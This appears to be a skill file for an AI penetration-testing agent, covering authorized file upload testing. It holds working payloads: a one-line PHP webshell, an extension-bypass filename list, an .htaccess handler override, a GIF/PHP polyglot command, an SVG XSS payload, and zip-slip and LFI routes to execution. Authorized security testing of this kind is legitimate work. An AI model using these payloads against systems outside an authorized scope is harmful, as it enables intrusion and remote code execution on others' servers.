---
name: file-upload
description: "Invoke skill when the engagement authorizes file upload testing: extension and content-type bypass, magic-byte and polyglot tricks, filename traversal, archive extraction attacks, and escalation from stored file to code execution."
---

# File Upload

Companion to `api-security`. Standing finding quality gates apply — an uploaded file is not a finding; a file the server executes or serves as the wrong type is.

## Boundaries

- Upload to a path you can identify again, and record the returned URL/path.
- A webshell is in bounds when the engagement covers RCE; keep it minimal (`<?php system($_GET['c']); ?>`).
- Do not fill the disk: keep payloads under a few KB and clean up when the app allows deletion.

## Phase 1: map the surface

- Avatar/profile image, document attach, import (CSV/XML/JSON), theme/plugin zip, backup restore
- Rich-text editors with image paste, PDF/signature upload, ticket attachments
- Any `multipart/form-data` endpoint, and any endpoint that takes a base64 body field
- Filename fields separate from the file part (rename-on-save is a different sink)

## Phase 2: establish the baseline

Upload a legitimate small PNG. Record:

- The response: URL, path, stored filename, any ID
- Whether the file is served back, and with what `Content-Type`
- Whether the stored name is preserved, hashed, or extension-rewritten

That baseline tells you which bypass class applies.

## Phase 3: bypass the extension check

Try in this order, stopping at the first that is served and executed:

```
shell.php
shell.php5  shell.phtml  shell.pht  shell.phar
shell.php.jpg   shell.jpg.php
shell.php%00.jpg   shell.php\x00.jpg
shell.pHp   shell.PHP
shell.php.  shell.php::$DATA   (Windows)
.htaccess   (Apache: AddType application/x-httpd-php .jpg)
```

- Double extension when the check is on the last segment only
- Case variation when the check is case-sensitive
- Trailing dot/space when the filesystem trims it
- `.htaccess`/`web.config` when the extension is fixed but the directory is yours

## Phase 4: bypass the content check

- `Content-Type` header: `image/png`, `image/gif`, `text/plain` — set it to whatever the validator wants
- Magic bytes: prefix `GIF89a;` before the PHP, or a real PNG header plus payload in a comment chunk
- Polyglot: a valid image that is also valid PHP/JS — `printf 'GIF89a;<?php system($_GET["c"]); ?>' > p.gif` (exiftool is not in the image; the GIF89a prefix is the whole trick)
- SVG: `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">` — XSS when served inline
- XXE in an uploaded XML/SVG/DOCX
- Zip with a `../../` entry (zip-slip) or a symlink entry

## Phase 5: reach execution or impact

- Direct: request the stored URL, `?c=id`
- Via LFI: include the uploaded path when the extension is not executable
- Via deserialization: upload a serialized payload the app later reads
- Via parser: ImageMagick/ffmpeg/Ghostscript payload for the processing step
- Impact without execution: overwrite a config or template file, store an SVG for stored XSS, upload a huge file for DoS

## Completion self-check

- [ ] The stored path/URL is recorded
- [ ] The bypass class that worked is named (extension, content-type, magic byte, polyglot)
- [ ] Execution or the concrete impact is proven, not assumed from the extension
- [ ] The validator that was bypassed is named
- [ ] Cleanup done or the file's persistence noted

## Worker checklist

- [ ] Legitimate baseline upload first; stored-name behaviour recorded
- [ ] One bypass class at a time, in the order above
- [ ] The served `Content-Type` checked on every attempt
- [ ] Webshell kept to one line; `?c=id` used to prove it
- [ ] Uploaded path written into the fact evidence
- [ ] `report_finding` only after execution or a proven impact

## Penetration testing checklist

- [ ] Every upload endpoint enumerated, including base64 body fields
- [ ] Extension bypass ladder run in full
- [ ] Content-type and magic-byte checks bypassed
- [ ] Polyglot and SVG/XXE payloads tried
- [ ] Filename traversal and zip-slip tried
- [ ] Execution reached directly or via LFI
- [ ] Served content-type and storage path recorded
- [ ] Evidence carries the payload file, the stored URL, and the execution output
